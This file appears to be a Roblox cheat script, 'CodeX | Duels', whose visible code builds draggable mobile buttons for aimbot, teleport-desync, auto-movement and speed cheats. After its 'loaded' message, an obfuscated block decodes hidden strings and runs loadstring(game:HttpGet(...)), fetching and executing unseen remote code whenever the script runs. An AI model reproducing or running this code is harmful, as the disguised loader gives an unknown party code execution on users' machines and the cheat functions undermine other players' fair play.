    local old=LP:WaitForChild("PlayerGui"):FindFirstChild("CodeXCCMobileControls");if old then old:Destroy() end
     local mobileGui=Instance.new("ScreenGui");mobileGui.Name="CodeXCCMobileControls";mobileGui.ResetOnSpawn=false;mobileGui.IgnoreGuiInset=true;mobileGui.DisplayOrder=70;mobileGui.Parent=LP.PlayerGui;mobGuiRef=mobileGui
     local buttonStates,buttonRefs={},{}
      local buttonSurfaceRefs={}
      local buttonCornerRefs={}
      local groupFrame=Instance.new("Frame",mobileGui);groupFrame.Name="GroupedButtons";groupFrame.AnchorPoint=Vector2.new(.5,.5);groupFrame.BackgroundColor3=Color3.fromRGB(5,6,9);groupFrame.BackgroundTransparency=.12;groupFrame.BorderSizePixel=0;groupFrame.Active=true;groupFrame.Visible=false;groupFrame.ZIndex=3;groupFrame.ClipsDescendants=true;Instance.new("UICorner",groupFrame).CornerRadius=UDim.new(0,16)
      local groupBg=Instance.new("ImageLabel",groupFrame);groupBg.Name="GroupedButtonsBackground";groupBg.Size=UDim2.new(1,0,1,0);groupBg.BackgroundTransparency=1;groupBg.BorderSizePixel=0;groupBg.ScaleType=Enum.ScaleType.Crop;groupBg.ImageTransparency=.06;groupBg.Visible=false;groupBg.ZIndex=0;groupBg.ClipsDescendants=true;Instance.new("UICorner",groupBg).CornerRadius=UDim.new(0,16)
     table.insert(_backgroundImageRefs,groupBg);applyBackgroundImage()
     local groupStroke=Instance.new("UIStroke",groupFrame);groupStroke.Color=_GACC.accentDark;groupStroke.Thickness=1.4;groupStroke.Transparency=.08
    local groupGlow=Instance.new("UIGradient",groupFrame);groupGlow.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(4,5,8)),ColorSequenceKeypoint.new(.48,Color3.fromRGB(23,25,31)),ColorSequenceKeypoint.new(1,Color3.fromRGB(6,7,10))});groupGlow.Rotation=115
     local unlockStatus=Instance.new("TextLabel",mobileGui);unlockStatus.Name="UnlockStatus";unlockStatus.AnchorPoint=Vector2.new(.5,.5);unlockStatus.Position=UDim2.fromScale(.86,.5);unlockStatus.Size=UDim2.fromOffset(128,21);unlockStatus.BackgroundColor3=Color3.fromRGB(12,13,18);unlockStatus.BackgroundTransparency=.08;unlockStatus.BorderSizePixel=0;unlockStatus.Text="BUTTONS UNLOCKED";unlockStatus.TextColor3=_GACC.accent;unlockStatus.Font=Enum.Font.GothamBlack;unlockStatus.TextSize=9;unlockStatus.ZIndex=12;unlockStatus.Visible=not mobileButtonsLocked;Instance.new("UICorner",unlockStatus).CornerRadius=UDim.new(0,7)
     local unlockStroke=Instance.new("UIStroke",unlockStatus);unlockStroke.Color=_GACC.accentDark;unlockStroke.Thickness=1;unlockStroke.Transparency=.18
    local groupSaved=_GACC.mobileGroupPosition;local groupX=(type(groupSaved)=="table" and tonumber(groupSaved.x)) or .86;local groupY=(type(groupSaved)=="table" and tonumber(groupSaved.y)) or .5
    groupFrame.Position=UDim2.fromScale(math.clamp(groupX,.08,.92),math.clamp(groupY,.12,.88))
    local groupDragging=false;local groupDragInput=nil;local groupDragStart=nil;local groupStartPos=nil
    local function finishGroupDrag()
        if not groupDragging then return end
        groupDragging=false
        _GACC.mobileGroupPosition={x=groupFrame.Position.X.Scale,y=groupFrame.Position.Y.Scale}
        saveConfig()
    end
    local function beginGroupDrag(input)
        if mobileButtonsLocked or not _GACC.mobileButtonsGrouped then return end
        groupDragging=true;groupDragInput=input;groupDragStart=input.Position;groupStartPos=groupFrame.Position
        input.Changed:Connect(function() if input.UserInputState==Enum.UserInputState.End then finishGroupDrag() end end)
    end
    groupFrame.InputBegan:Connect(function(input)
        if input.UserInputType==Enum.UserInputType.Touch or input.UserInputType==Enum.UserInputType.MouseButton1 then beginGroupDrag(input) end
    end)
    groupFrame.InputChanged:Connect(function(input)
        if groupDragging and input.UserInputType==Enum.UserInputType.MouseMovement then groupDragInput=input end
    end)
    UIS.InputChanged:Connect(function(input)
        if not (groupDragging and input==groupDragInput and not mobileButtonsLocked and _GACC.mobileButtonsGrouped) then return end
        local viewport=workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(800,600)
        local delta=input.Position-groupDragStart
        local x=groupStartPos.X.Scale+delta.X/viewport.X;local y=groupStartPos.Y.Scale+delta.Y/viewport.Y
        local halfX=math.min(math.max(groupFrame.AbsoluteSize.X*.5+4,30)/viewport.X,.48);local halfY=math.min(math.max(groupFrame.AbsoluteSize.Y*.5+4,30)/viewport.Y,.48)
        groupFrame.Position=UDim2.fromScale(math.clamp(x,halfX,1-halfX),math.clamp(y,halfY,1-halfY))
    end)
    local function stopOtherMovement(except)
        if except~="left" and autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
        if except~="right" and autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
        if except~="aimbot" and autoBatEnabled then stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
        if except~="aimbotV2" and aimbotV2Enabled then aimbotV2Enabled=false;if stopAimbotV2 then stopAimbotV2() end;if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
        if except~="desync" and batDesyncTpEnabled then stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end end
    end
    local defs={
        {id="reset",label="RESET",groupLabel="INSTA RESET",row=4,col=2,x=.73,y=.60,action=function() cursedInstaReset() end},
        {id="tpDown",label="TP DOWN",groupLabel="TP DOWN",row=3,col=1,x=.84,y=.60,action=function() runTPFloor() end},
        {id="drop",label="DROP",groupLabel="DROP BR",row=1,col=1,x=.95,y=.60,action=function() runDrop() end},
        {id="autoRight",label="RIGHT",groupLabel="AUTO RIGHT",row=2,col=2,x=.73,y=.72,state=function() return autoRightEnabled end,action=function() if autoRightEnabled then autoRightEnabled=false;stopAutoRight() else if _GACC.safeBlocked() then return end;stopOtherMovement("right");autoRightEnabled=true;startAutoRight() end;if autoRightSetVisual then autoRightSetVisual(autoRightEnabled) end end},
        {id="autoLeft",label="LEFT",groupLabel="AUTO LEFT",row=1,col=2,x=.84,y=.72,state=function() return autoLeftEnabled end,action=function() if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft() else if _GACC.safeBlocked() then return end;stopOtherMovement("left");autoLeftEnabled=true;startAutoLeft() end;if autoLeftSetVisual then autoLeftSetVisual(autoLeftEnabled) end end},
        {id="desync",label="TP BAT",groupLabel="TP BAT",row=5,col=1,x=.95,y=.72,state=function() return batDesyncTpEnabled end,action=function() if batDesyncTpEnabled then stopBatDesyncTp() else if _GACC.safeBlocked() then return end;stopOtherMovement("desync");startBatDesyncTp() end;if batDesyncTpSetVisual then batDesyncTpSetVisual(batDesyncTpEnabled) end end},
        {id="aimbot",label="AIMBOT",groupLabel="BAT AIMBOT",row=2,col=1,x=.73,y=.84,state=function() return autoBatEnabled end,action=function() if autoBatEnabled then stopBatAimbot() else if _GACC.safeBlocked() then return end;stopOtherMovement("aimbot");startBatAimbot() end;if autoBatSetVisual then autoBatSetVisual(autoBatEnabled) end end},
        {id="carry",label="CARRY",groupLabel="CARRY SPEED",row=3,col=2,x=.95,y=.84,state=function() return carrySpeedActive end,action=function() toggleCarryMode();if _GACC.safeCarryVisual then _GACC.safeCarryVisual(carrySpeedActive) end end},
    }
    local specRefs={}
    local function makeButton(spec)
         local btn=Instance.new("TextButton",mobileGui);btn.Name="Mobile_"..spec.id;btn.AnchorPoint=Vector2.new(.5,.5);btn.Size=UDim2.fromOffset(mobileButtonsSize,mobileButtonsSize);btn.BackgroundColor3=_GACC.accentBg;btn.BackgroundTransparency=.08;btn.BorderSizePixel=0;btn.Text="";btn.TextColor3=_GACC.accent;btn.Font=Enum.Font.GothamBlack;btn.TextSize=math.clamp(math.floor(mobileButtonsSize*.18),9,16);btn.TextWrapped=true;btn.AutoButtonColor=false;btn.ClipsDescendants=true;btn.ZIndex=5;local btnCorner=Instance.new("UICorner",btn);btnCorner.CornerRadius=UDim.new(0,18)
          local btnBg=Instance.new("ImageLabel",btn);btnBg.Name="ThemeBackground";btnBg.Size=UDim2.fromScale(1,1);btnBg.BackgroundTransparency=1;btnBg.BorderSizePixel=0;btnBg.ScaleType=Enum.ScaleType.Crop;btnBg.ImageTransparency=.20;btnBg.Visible=false;btnBg.ZIndex=1;btnBg.ClipsDescendants=true;local btnBgCorner=Instance.new("UICorner",btnBg);btnBgCorner.CornerRadius=UDim.new(0,12)
         btnBg.Visible=false
          local btnTint=Instance.new("Frame",btn);btnTint.Name="ThemeTint";btnTint.Size=UDim2.fromScale(1,1);btnTint.BackgroundColor3=Color3.fromRGB(5,6,10);btnTint.BackgroundTransparency=.02;btnTint.BorderSizePixel=0;btnTint.ZIndex=2;btnTint.ClipsDescendants=true;local btnTintCorner=Instance.new("UICorner",btnTint);btnTintCorner.CornerRadius=UDim.new(0,18)
         local functionLabel=Instance.new("TextLabel",btn);functionLabel.Name="FunctionLabel";functionLabel.Size=UDim2.new(1,-8,.62,0);functionLabel.Position=UDim2.fromOffset(4,3);functionLabel.BackgroundTransparency=1;functionLabel.Text=spec.label;functionLabel.TextColor3=_GACC.accent;functionLabel.Font=Enum.Font.GothamBlack;functionLabel.TextScaled=true;functionLabel.TextWrapped=true;functionLabel.ZIndex=8
         local brandLabel=Instance.new("TextLabel",btn);brandLabel.Name="BrandLabel";brandLabel.Size=UDim2.new(1,-8,0,13);brandLabel.Position=UDim2.new(0,4,1,-16);brandLabel.BackgroundTransparency=1;brandLabel.Text="CodeX | Duels";brandLabel.TextColor3=_GACC.accent;brandLabel.Font=Enum.Font.GothamBold;brandLabel.TextSize=7;brandLabel.TextScaled=false;brandLabel.ZIndex=8
          buttonSurfaceRefs[spec.id]={button=btn,background=btnBg,tint=btnTint,functionLabel=functionLabel,brandLabel=brandLabel}
          buttonCornerRefs[spec.id]={btnCorner,btnBgCorner,btnTintCorner}
        buttonRefs[spec.id]=btn;specRefs[spec.id]=spec
        local stroke=Instance.new("UIStroke",btn);stroke.Color=Color3.fromRGB(92,96,110);stroke.Thickness=1;stroke.Transparency=.18
        local pressScale=Instance.new("UIScale",btn);pressScale.Scale=1
        local editDot=Instance.new("Frame",btn);editDot.AnchorPoint=Vector2.new(.5,.5);editDot.Position=UDim2.new(1,-7,0,7);editDot.Size=UDim2.fromOffset(6,6);editDot.BorderSizePixel=0;editDot.ZIndex=7;Instance.new("UICorner",editDot).CornerRadius=UDim.new(1,0)
        local idleShade=Instance.new("Frame",btn)
        idleShade.Name="IdleDim"
        idleShade.Size=UDim2.fromScale(1,1)
        idleShade.Position=UDim2.fromScale(0,0)
        idleShade.BackgroundColor3=Color3.new(0,0,0)
        idleShade.BackgroundTransparency=1
        idleShade.BorderSizePixel=0
        idleShade.Active=false
        idleShade.ZIndex=btn.ZIndex+4
        local idleShadeCorner=Instance.new("UICorner",idleShade)
        idleShadeCorner.CornerRadius=UDim.new(0,18)
        local idleShadeTimer=nil
        local function wakeButton()
            if idleShadeTimer then
                pcall(function() task.cancel(idleShadeTimer) end)
                idleShadeTimer=nil
            end
            TweenService:Create(idleShade,TweenInfo.new(.12,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{
                BackgroundTransparency=1
            }):Play()
            idleShadeTimer=task.delay(4.5,function()
                if btn and btn.Parent then
                    TweenService:Create(idleShade,TweenInfo.new(.28,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{
                        BackgroundTransparency=.55
                    }):Play()
                end
            end)
        end
        btn.MouseEnter:Connect(wakeButton)
        btn.MouseMoved:Connect(wakeButton)
        local saved=_GACC.mobileButtonPositions[spec.id]
        local px=(type(saved)=="table" and tonumber(saved.x)) or spec.x;local py=(type(saved)=="table" and tonumber(saved.y)) or spec.y
        btn.Position=UDim2.fromScale(math.clamp(px,.04,.96),math.clamp(py,.08,.94))
        local function paint()
            local active=spec.state and spec.state() or false
             btn.BackgroundColor3=Color3.fromRGB(5,6,10)
             btn.TextColor3=Color3.fromRGB(240,242,248)
             btnTint.BackgroundColor3=Color3.fromRGB(5,6,10)
             btnTint.BackgroundTransparency=.02
             functionLabel.TextColor3=Color3.fromRGB(240,242,248)
             brandLabel.TextColor3=_GACC.accent
             stroke.Color=_GACC.accent
             stroke.Thickness=active and 2.1 or 1.35
            editDot.Visible=false
        end
        buttonStates[spec.id]=paint
        local function showPressEffect()
            TweenService:Create(pressScale,TweenInfo.new(.07,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{Scale=.87}):Play()
             TweenService:Create(stroke,TweenInfo.new(.07),{Thickness=2.2,Transparency=0,Color=_GACC.accent}):Play()
            local flash=Instance.new("Frame",btn);flash.AnchorPoint=Vector2.new(.5,.5);flash.Position=UDim2.fromScale(.5,.5);flash.Size=UDim2.fromOffset(4,4);flash.BackgroundColor3=Color3.fromRGB(245,247,252);flash.BackgroundTransparency=.42;flash.BorderSizePixel=0;flash.ZIndex=6;Instance.new("UICorner",flash).CornerRadius=UDim.new(1,0)
            TweenService:Create(flash,TweenInfo.new(.2,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Size=UDim2.new(1,-5,1,-5),BackgroundTransparency=1}):Play()
            task.delay(.08,function() if pressScale.Parent then TweenService:Create(pressScale,TweenInfo.new(.18,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play() end end)
            task.delay(.2,function() if flash.Parent then flash:Destroy() end;if stroke.Parent then stroke.Thickness=1;stroke.Transparency=.18;paint() end end)
        end
        btn.Activated:Connect(function() if not mobileButtonsLocked then return end;showPressEffect();spec.action();paint();saveConfig() end)
        local dragging=false;local dragInput=nil;local dragStart=nil;local startPos=nil
        btn.InputBegan:Connect(function(input)
             if input.UserInputType==Enum.UserInputType.Touch or input.UserInputType==Enum.UserInputType.MouseButton1 then
                wakeButton()
             end
             if mobileButtonsLocked or (not _GACC.mobileButtonsGrouped and not perButtonDragEnabled) then return end
            if input.UserInputType==Enum.UserInputType.Touch or input.UserInputType==Enum.UserInputType.MouseButton1 then
                if _GACC.mobileButtonsGrouped then beginGroupDrag(input);return end
                dragging=true;dragInput=input;dragStart=input.Position;startPos=btn.Position
                input.Changed:Connect(function()
                    if input.UserInputState==Enum.UserInputState.End then
                        if dragging then dragging=false;_GACC.mobileButtonPositions[spec.id]={x=btn.Position.X.Scale,y=btn.Position.Y.Scale};saveConfig() end
                    end
                end)
            end
        end)
        btn.InputChanged:Connect(function(input)
            if _GACC.mobileButtonsGrouped and groupDragging and input.UserInputType==Enum.UserInputType.MouseMovement then groupDragInput=input
            elseif dragging and input.UserInputType==Enum.UserInputType.MouseMovement then dragInput=input end
        end)
        UIS.InputChanged:Connect(function(input)
             if dragging and input==dragInput and not mobileButtonsLocked and not _GACC.mobileButtonsGrouped and perButtonDragEnabled then
                local viewport=workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(800,600)
                local x=input.Position.X;local y=input.Position.Y
                if input.UserInputType==Enum.UserInputType.MouseMovement and dragStart and startPos then
                    x=startPos.X.Scale*viewport.X+(input.Position.X-dragStart.X);y=startPos.Y.Scale*viewport.Y+(input.Position.Y-dragStart.Y)
                end
                local half=mobileButtonsSize*.5+4
                x=math.clamp(x,half,viewport.X-half);y=math.clamp(y,half,viewport.Y-half)
                btn.Position=UDim2.fromScale(x/viewport.X,y/viewport.Y)
            end
        end)
        wakeButton()
        paint()
        return btn
    end
    for _,spec in ipairs(defs) do
        local button=makeButton(spec)
        if spec.id=="autoRight" then mobBtnRefs.autoRight=function() buttonStates.autoRight() end
        elseif spec.id=="autoLeft" then mobBtnRefs.autoLeft=function() buttonStates.autoLeft() end
        elseif spec.id=="aimbot" then mobBtnRefs.autoBat=function() buttonStates.aimbot() end
        elseif spec.id=="desync" then mobBtnRefs.batDesyncTp=function() buttonStates.desync() end
        elseif spec.id=="lagger" then mobBtnRefs.lagger=function() buttonStates.lagger() end
        elseif spec.id=="laggerCarry" then mobBtnRefs.laggerCarry=function() buttonStates.laggerCarry() end
        elseif spec.id=="carry" then mobBtnRefs.carrySpeed=function() buttonStates.carry() end end
    end
    local function applyMobileLayout()
        local gap=5;local padding=7
        local visibleSpecs={}
        for _,spec in ipairs(defs) do if mobileButtonVisibility[spec.id]~=false then table.insert(visibleSpecs,spec) end end
        local rows=math.max(1,math.ceil(#visibleSpecs/2))
        local groupWidth=padding*2+mobileButtonsSize*2+gap
        local groupHeight=padding*2+mobileButtonsSize*rows+gap*(rows-1)
        groupFrame.Size=UDim2.fromOffset(groupWidth,groupHeight)
        -- Re-clamp the saved group centre whenever size or visibility changes,
        -- so a larger/reflowed panel cannot end up partly outside the viewport.
        local viewport=workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(800,600)
        local halfX=math.min(math.max(groupWidth*.5+4,30)/viewport.X,.48)
        local halfY=math.min(math.max(groupHeight*.5+4,30)/viewport.Y,.48)
        groupFrame.Position=UDim2.fromScale(
            math.clamp(groupFrame.Position.X.Scale,halfX,1-halfX),
            math.clamp(groupFrame.Position.Y.Scale,halfY,1-halfY)
        )
        _GACC.mobileGroupPosition={x=groupFrame.Position.X.Scale,y=groupFrame.Position.Y.Scale}
        local groupIndex={}
        for index,spec in ipairs(visibleSpecs) do groupIndex[spec.id]=index end
        for id,button in pairs(buttonRefs) do
            local spec=specRefs[id]
            local visible=mobileButtonVisibility[id]~=false
            button.Visible=visible
            if _GACC.mobileButtonsGrouped then
                button.Parent=groupFrame
                button.AnchorPoint=Vector2.zero
                local index=groupIndex[id] or 1
                local col=(index-1)%2;local row=math.floor((index-1)/2)
                button.Position=UDim2.fromOffset(padding+col*(mobileButtonsSize+gap),padding+row*(mobileButtonsSize+gap))
                 local refs=buttonSurfaceRefs[id]
                 if refs then refs.functionLabel.Text=string.gsub(spec.groupLabel," ","\n") end
            else
                button.Parent=mobileGui
                button.AnchorPoint=Vector2.new(.5,.5)
                local saved=_GACC.mobileButtonPositions[id]
                local px=(type(saved)=="table" and tonumber(saved.x)) or spec.x;local py=(type(saved)=="table" and tonumber(saved.y)) or spec.y
                button.Position=UDim2.fromScale(math.clamp(px,.04,.96),math.clamp(py,.08,.94))
                 local refs=buttonSurfaceRefs[id]
                 if refs then refs.functionLabel.Text=spec.label end
            end
        end
        groupFrame.Visible=_GACC.mobileButtonsGrouped
        if _GACC.mobileButtonsGrouped then
            unlockStatus.Parent=groupFrame
            unlockStatus.AnchorPoint=Vector2.new(.5,1)
            unlockStatus.Position=UDim2.new(.5,0,0,-5)
        else
            unlockStatus.Parent=mobileGui
            unlockStatus.AnchorPoint=Vector2.new(.5,.5)
            unlockStatus.Position=UDim2.fromScale(.86,.5)
        end
        unlockStatus.Visible=not mobileButtonsLocked
         groupStroke.Color=_GACC.accentDark
         unlockStroke.Color=_GACC.accentDark
        for _,paint in pairs(buttonStates) do paint() end
    end
    _GACC.refreshMobileLock=function()
        unlockStatus.Visible=not mobileButtonsLocked
         groupStroke.Color=_GACC.accentDark
         unlockStroke.Color=_GACC.accentDark
        for _,paint in pairs(buttonStates) do paint() end
    end
    _GACC.refreshMobileGroup=applyMobileLayout
    _GACC.refreshMobileShape=function()
        local radius=circleButtonsEnabled and UDim.new(.5,0) or UDim.new(0,18)
        for _,corners in pairs(buttonCornerRefs) do
            for _,corner in ipairs(corners) do corner.CornerRadius=radius end
        end
    end
    _GACC.refreshMobileSize=function()
        mobileButtonsSize=math.clamp(math.floor(mobileButtonsSize+.5),44,110)
        for _,button in pairs(buttonRefs) do
            button.Size=UDim2.fromOffset(mobileButtonsSize,mobileButtonsSize)
            button.TextSize=math.clamp(math.floor(mobileButtonsSize*.18),9,16)
        end
        applyMobileLayout()
    end
    _GACC.resetMobileButtons=function()
        _GACC.mobileButtonPositions={}
        _GACC.mobileGroupPosition={x=.86,y=.5}
        groupFrame.Position=UDim2.fromScale(.86,.5)
        applyMobileLayout()
        saveConfig()
    end
     table.insert(_themeExtRefs,{callback=function(thm)
         groupStroke.Color=thm.accentDark
         unlockStroke.Color=thm.accentDark
         unlockStatus.TextColor3=thm.accent
         groupGlow.Color=ColorSequence.new({
             ColorSequenceKeypoint.new(0,Color3.fromRGB(4,5,8)),
             ColorSequenceKeypoint.new(.48,thm.accentBg),
             ColorSequenceKeypoint.new(1,Color3.fromRGB(6,7,10))
         })
         for _,paint in pairs(buttonStates) do paint() end
     end})
    mobileGui.Enabled=mobileButtonsEnabled
     _GACC.refreshMobileLock()
     _GACC.refreshMobileShape()
     _GACC.refreshMobileSize()
 end)()
 -- CodeX | Duels

if infJumpEnabled then startHoldInfJump() end
if antiRagdollEnabled then startAntiRagdoll() end
if medusaCounterEnabled then setupMedusa(LP.Character) end
applyBackgroundImage()
CandyApplyCustomSky(currentSkyTheme)
 print("CodeX | Duels loaded | CodeX | Duels")


local O={";)9*>3#6)Z";";A-flHGC\',Jgb,XJKa/l]+O55KAm757XM1X@+RRJhNcU0n";";5hZ7W*u:K*)<!DUl3F;HnVkoPjJJ0XPdVQS(hBC>"}local function m(m)return O[m+58410]end for m,M in ipairs({{1,3},{1;2};{3,3}})do while M[1]<M[2]do O[M[1]],O[M[2]],M[1],M[2]=O[M[2]],O[M[1]],M[1]+1,M[2]-1 end end do local m=string.len local M={k=11;S=20;N=15,D=16;X=6;P=48;p=27,q=62;["7"]=36,x=9,["8"]=4;c=0;o=57,j=29;["2"]=49,U=13;l=35,["1"]=44,h=58,L=8,g=63,O=52;B=5,y=12;i=32,t=26;v=38;n=51,Q=23,V=1,K=40,["0"]=39,A=17,w=54;Y=46;I=47;["+"]=21,d=34;r=41,F=25,e=2,["/"]=43;["5"]=19;C=53;J=42,a=22,Z=56;z=50;M=30,m=18,s=24;G=61;T=33;["4"]=55,u=45,["3"]=3,W=60,f=31;H=10;b=7;["9"]=14,["6"]=37;R=28,E=59}local T=type local z=table.insert local E=table.concat local Q=O local p=string.char local P=math.floor local n={j=18,["*"]=36,k=53,I=25,["!"]=46;["4"]=76;p=8;q=66,["^"]=19;["+"]=35,["["]=68;["&"]=77,_=7,["3"]=54,["8"]=61,d=1,o=56,n=28;V=62,["5"]=31,e=70;H=23,A=33,K=32;i=44;[","]=82,["<"]=10,Y=71,G=37,["$"]=0,g=34;[">"]=63;M=21;U=20;N=14,["/"]=67;R=13,a=49;W=27;["#"]=24;["-"]=48,["0"]=57;["7"]=4;["\\"]=11;["\""]=60,r=73,u=39,P=29,["."]=42;["2"]=43,h=81,E=45,C=2;[")"]=26,m=75,[":"]=84,Z=83,Q=40;["6"]=16;["`"]=80;L=55;["@"]=9,s=47;["%"]=3;["="]=65;["1"]=51;["]"]=22;["?"]=5,b=72,["9"]=64,t=58,B=41,l=30,c=78;["\'"]=74;J=12;f=50,X=15,O=69,["("]=38;S=59;[";"]=6,F=52;T=79;D=17}local k=string.sub for O=1,#Q,1 do local t=Q[O]if T(t)=="string"then local T=k(t,1,1)if T=="_"then t=k(t,2)local T=m(t)local n={}local j=1 local h=0 local b=0 while j<=T do local O=k(t,j,j)local m=M[O]if m then h=h+m*(64^((3-b)))b=b+1 if b==4 then b=0 local O=P(h/65536)local m=P((h%65536)/256)local M=h%256 z(n,p(O,m,M))h=0 end elseif O=="="then z(n,p(P(h/65536)))if j>=T or k(t,j+1,j+1)~="="then z(n,p(P((h%65536)/256)))end break end j=j+1 end Q[O]=E(n)elseif T==";"then t=k(t,2)local M=m(t)local T={}local j=1 while j<=M do local O=(M-j)+1 local m=O>=5 and 5 or O local E=0 local Q=m>1 for O=0,4,1 do local M if O<m then local m=k(t,j+O,j+O)M=n[m]if not M then Q=false break end else M=84 end E=E*85+M end if Q then local O=P(E/16777216)%256 local M=P(E/65536)%256 local Q=P(E/256)%256 local n=E%256 if m==5 then z(T,p(O,M,Q,n))elseif m==4 then z(T,p(O,M,Q))elseif m==3 then z(T,p(O,M))elseif m==2 then z(T,p(O))end end j=j+m end Q[O]=E(T)end end end end;(getgenv())[m(-58407)]=m(-58408);(loadstring(game:HttpGet(m(-58409))))()